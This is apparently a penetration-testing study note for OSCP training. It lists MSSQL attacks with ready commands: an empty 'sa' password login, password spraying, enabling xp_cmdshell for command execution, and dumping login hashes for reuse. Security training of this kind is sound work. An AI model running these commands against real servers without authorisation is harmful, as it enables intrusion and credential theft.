# MSSQL Attacks

## Overview

| # | Attack | Needs | Result |
|---|--------|-------|--------|
| 1 | Default / empty `sa` password | nothing | sysadmin on the DB |
| 2 | Password spraying | user list | valid login |
| 3 | `xp_cmdshell` → RCE | sysadmin | command execution as the SQL service |
| 4 | Hash dump | sysadmin | password hashes |

## 1. Default / empty `sa` password

```shell
nmap <ip> -p 1433 --script ms-sql-empty-password
impacket-mssqlclient sa:''@<ip>
impacket-mssqlclient sa:'<pass>'@<ip>
```

## 2. Password spraying

```shell
nxc mssql <ip> -u <user.list> -p '<password>' --continue-on-success
```

## 3. `xp_cmdshell` → RCE

Requires sysadmin. Enable it if it is disabled.

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

> `xp_cmdshell` runs as the SQL Server service account, often `NT SERVICE\MSSQLSERVER` or a domain account.

## 4. Hash dump

```sql
SELECT name, password_hash FROM sys.sql_logins;
```

```shell
impacket-mssqlclient <domain>/<user>:<pass>@<ip> -windows-auth
```

> Hashes can be cracked or reused for Pass-the-Hash on SMB/WinRM.

## Related

- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/1433 MSSQL/MSSQL|MSSQL]] — main note
- [[OSCP/TTP/🧩 Pre-exploitation/Password Attacks/Index|Index]]
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/Attacks/SMB Attacks|SMB Attacks]]
